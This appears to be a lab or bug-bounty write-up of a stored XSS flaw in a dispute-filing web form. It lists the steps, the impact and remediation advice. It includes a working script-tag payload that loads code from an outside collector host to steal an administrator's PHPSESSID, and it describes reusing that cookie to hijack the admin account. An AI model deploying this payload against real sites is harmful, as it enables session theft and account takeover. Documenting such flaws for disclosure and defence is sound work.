## Title
Stored XSS in DisputeDesk File Dispute Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the File Dispute form at `https://disputedesk.pwnedbox.site/`. User input submitted to the `Name` and `Description` fields is stored and rendered in the admin panel without context-aware output encoding. An unauthenticated attacker can submit an external script payload that fires when an administrator views the enquiry, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://disputedesk.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```

## POC / Steps to Reproduce
1. Interact with the interface at `https://disputedesk.pwnedbox.site/` and submit the payloads at the `File Dispute` form as seen below.
    <img width="1920" height="1080" alt="SCR-20261130-tabl" src="https://github.com/user-attachments/assets/44b482c9-2a8d-41bb-a158-b2949e85127e" />

2. Login to the admin panel to view the submitted enquiry and see if the payload is reflected in the source code.
  - Here it can be seen that it reflects in two input boxes.
    <img width="1920" height="1080" alt="SCR-20261130-tafz" src="https://github.com/user-attachments/assets/bd17ac66-d444-40ec-b046-32e8ca84e771" />
    <img width="1920" height="1080" alt="SCR-20261130-tbjc" src="https://github.com/user-attachments/assets/679537a8-d8d3-4d83-988e-48262fa45f28" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="1920" height="1080" alt="SCR-20261130-tatr" src="https://github.com/user-attachments/assets/49442ef8-b30c-4922-ab19-a30ed8715e76" />

4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="1920" height="1080" alt="SCR-20261130-taxo" src="https://github.com/user-attachments/assets/8960d0b6-f85e-4359-9ffc-785b6be04da8" />
    <img width="1920" height="1080" alt="SCR-20261130-tbaq" src="https://github.com/user-attachments/assets/c2d2c53d-d218-4083-b5f6-db1ec88d17e1" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
